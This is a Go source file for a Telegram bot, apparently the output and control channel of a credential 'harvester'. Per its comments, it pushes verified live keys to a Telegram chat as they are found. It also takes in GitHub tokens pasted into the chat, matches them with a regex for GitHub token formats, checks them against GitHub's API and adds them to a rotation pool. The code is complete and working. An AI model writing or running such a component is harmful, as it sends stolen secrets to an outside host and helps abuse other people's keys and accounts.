// Package telegram sends verified keys to a chat and accepts GitHub tokens back.
//
// The bot is the harvester's only durable output and its only input: live keys
// are pushed the moment they verify, and a token pasted into the chat is
// validated and folded into the pool without a restart.
package telegram

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"time"
)

const apiBase = "https://api.telegram.org/bot"

// Client is a thin Bot API transport.
type Client struct {
	token  string
	chatID string
	http   *http.Client
}

func New(token, chatID string) *Client {
	return &Client{
		token:  token,
		chatID: strings.TrimSpace(chatID),
		// Long polling holds a request open for up to 30s, so the timeout has
		// to sit above that or every poll looks like a network error.
		http: &http.Client{Timeout: 70 * time.Second},
	}
}

func (c *Client) Enabled() bool { return c.token != "" && c.chatID != "" }

func (c *Client) ChatID() string { return c.chatID }

func (c *Client) endpoint(method string) string { return apiBase + c.token + "/" + method }

// Send posts a message to the configured chat.
func (c *Client) Send(ctx context.Context, text string) error {
	return c.sendTo(ctx, c.chatID, text)
}

func (c *Client) sendTo(ctx context.Context, chatID, text string) error {
	if !c.Enabled() {
		return errors.New("telegram not configured")
	}
	return c.post(ctx, "sendMessage", map[string]any{
		"chat_id":                  chatID,
		"text":                     text,
		"disable_web_page_preview": true,
	})
}

func (c *Client) post(ctx context.Context, method string, payload any) error {
	raw, err := json.Marshal(payload)
	if err != nil {
		return err
	}
	req, err := http.NewRequestWithContext(ctx, "POST", c.endpoint(method), bytes.NewReader(raw))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")

	resp, err := c.http.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
		return fmt.Errorf("telegram %s: http %d: %s", method, resp.StatusCode, strings.TrimSpace(string(b)))
	}
	return nil
}

// Update is the subset of a Telegram update this bot cares about.
type Update struct {
	UpdateID int64 `json:"update_id"`
	Message  *struct {
		MessageID int64 `json:"message_id"`
		Chat      struct {
			ID int64 `json:"id"`
		} `json:"chat"`
		Text string `json:"text"`
	} `json:"message"`
}

// Updates long-polls for new messages. offset is the next update_id to fetch.
func (c *Client) Updates(ctx context.Context, offset int64, wait int) ([]Update, error) {
	raw, err := json.Marshal(map[string]any{
		"offset":          offset,
		"timeout":         wait,
		"allowed_updates": []string{"message"},
	})
	if err != nil {
		return nil, err
	}
	req, err := http.NewRequestWithContext(ctx, "POST", c.endpoint("getUpdates"), bytes.NewReader(raw))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/json")

	resp, err := c.http.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	var out struct {
		OK          bool     `json:"ok"`
		Description string   `json:"description"`
		Result      []Update `json:"result"`
	}
	if err := json.NewDecoder(io.LimitReader(resp.Body, 4<<20)).Decode(&out); err != nil {
		return nil, err
	}
	if !out.OK {
		return nil, fmt.Errorf("getUpdates: %s", out.Description)
	}
	return out.Result, nil
}

// ---------------------------------------------------------------------------
// GitHub token intake
// ---------------------------------------------------------------------------

var ghTokenRe = regexp.MustCompile(
	`\b(?:ghp_[A-Za-z0-9]{36}|github_pat_[A-Za-z0-9_]{82}|gho_[A-Za-z0-9]{36}|ghu_[A-Za-z0-9]{36}|ghs_[A-Za-z0-9]{36}|ghr_[A-Za-z0-9]{36})\b`)

// ExtractTokens pulls every GitHub token out of a message, deduplicated.
func ExtractTokens(text string) []string {
	var out []string
	seen := map[string]bool{}
	for _, m := range ghTokenRe.FindAllString(text, -1) {
		if !seen[m] {
			seen[m] = true
			out = append(out, m)
		}
	}
	return out
}

// TokenSink is what the bot hands validated tokens to.
type TokenSink interface {
	// AddToken stores a token and reports whether it was new.
	AddToken(tok string) bool
	// TokenStats describes the pool for the /tokens command.
	TokenStats() string
}

// Bot polls the chat and routes messages.
type Bot struct {
	c    *Client
	sink TokenSink
	// cmds maps a bare command name (no slash) to its reply. Keeping these in
	// a map rather than a switch means a new command is one entry in main.go.
	cmds map[string]func() string
	gh   *http.Client
}

// NewBot wires the bot. cmds is consulted for anything that is not a pasted
// token; /start and /help are built in.
func NewBot(c *Client, sink TokenSink, cmds map[string]func() string) *Bot {
	if cmds == nil {
		cmds = map[string]func() string{}
	}
	return &Bot{
		c:    c,
		sink: sink,
		cmds: cmds,
		gh:   &http.Client{Timeout: 20 * time.Second},
	}
}

// Run polls until the context is cancelled.
func (b *Bot) Run(ctx context.Context) error {
	if !b.c.Enabled() {
		return errors.New("telegram not configured")
	}
	var offset int64
	for {
		if ctx.Err() != nil {
			return nil
		}
		ups, err := b.c.Updates(ctx, offset, 30)
		if err != nil {
			if ctx.Err() != nil {
				return nil
			}
			// Back off rather than spin on a broken connection.
			select {
			case <-ctx.Done():
				return nil
			case <-time.After(5 * time.Second):
			}
			continue
		}
		for _, u := range ups {
			if u.UpdateID >= offset {
				offset = u.UpdateID + 1
			}
			if u.Message == nil || u.Message.Text == "" {
				continue
			}
			b.handle(ctx, u)
		}
	}
}

func (b *Bot) handle(ctx context.Context, u Update) {
	// Only the configured chat may feed tokens to the pool. Without this
	// anyone who finds the bot could inject tokens.
	chat := strconv.FormatInt(u.Message.Chat.ID, 10)
	if chat != b.c.ChatID() {
		return
	}
	text := strings.TrimSpace(u.Message.Text)

	if toks := ExtractTokens(text); len(toks) > 0 {
		lines := make([]string, 0, len(toks))
		for _, t := range toks {
			login, err := b.validate(ctx, t)
			if err != nil {
				lines = append(lines, fmt.Sprintf("✗ %s  %v", Mask(t), err))
				continue
			}
			if b.sink.AddToken(t) {
				lines = append(lines, fmt.Sprintf("✓ added %s  user=%s", Mask(t), login))
			} else {
				lines = append(lines, fmt.Sprintf("= already in pool %s", Mask(t)))
			}
		}
		b.c.sendTo(ctx, chat, strings.Join(lines, "\n"))
		return
	}

	if !strings.HasPrefix(text, "/") {
		return
	}
	// In a group Telegram appends the bot name: "/status@scrapy_rapy_bot".
	// Strip it, and any trailing argument, to get the bare command.
	name := strings.TrimPrefix(text, "/")
	if i := strings.IndexAny(name, " @"); i >= 0 {
		name = name[:i]
	}
	name = strings.ToLower(name)

	if name == "start" || name == "help" {
		b.c.sendTo(ctx, chat, b.help())
		return
	}
	if fn, ok := b.cmds[name]; ok {
		b.c.sendTo(ctx, chat, fn())
		return
	}
	b.c.sendTo(ctx, chat, "unknown command /"+name+"\n\n"+b.help())
}

func (b *Bot) help() string {
	names := make([]string, 0, len(b.cmds))
	for n := range b.cmds {
		names = append(names, "/"+n)
	}
	sort.Strings(names)
	return "harvester\n\n" +
		"paste a GitHub token to add it to the pool\n\n" +
		strings.Join(names, "\n") + "\n/help"
}

// validate confirms the token against GitHub before it enters the pool, so a
// typo does not burn a slot in the rotation.
func (b *Bot) validate(ctx context.Context, tok string) (string, error) {
	req, err := http.NewRequestWithContext(ctx, "GET", "https://api.github.com/user", nil)
	if err != nil {
		return "", err
	}
	req.Header.Set("Authorization", "Bearer "+tok)
	req.Header.Set("Accept", "application/vnd.github+json")
	req.Header.Set("User-Agent", "harvester/1.0")

	resp, err := b.gh.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	if resp.StatusCode == 401 {
		return "", errors.New("invalid token")
	}
	if resp.StatusCode != 200 {
		return "", fmt.Errorf("github http %d", resp.StatusCode)
	}
	var d struct {
		Login string `json:"login"`
	}
	_ = json.NewDecoder(io.LimitReader(resp.Body, 1<<20)).Decode(&d)
	return d.Login, nil
}

// Mask shortens a secret for display.
func Mask(k string) string {
	if len(k) <= 12 {
		return k
	}
	return k[:8] + "…" + k[len(k)-4:]
}
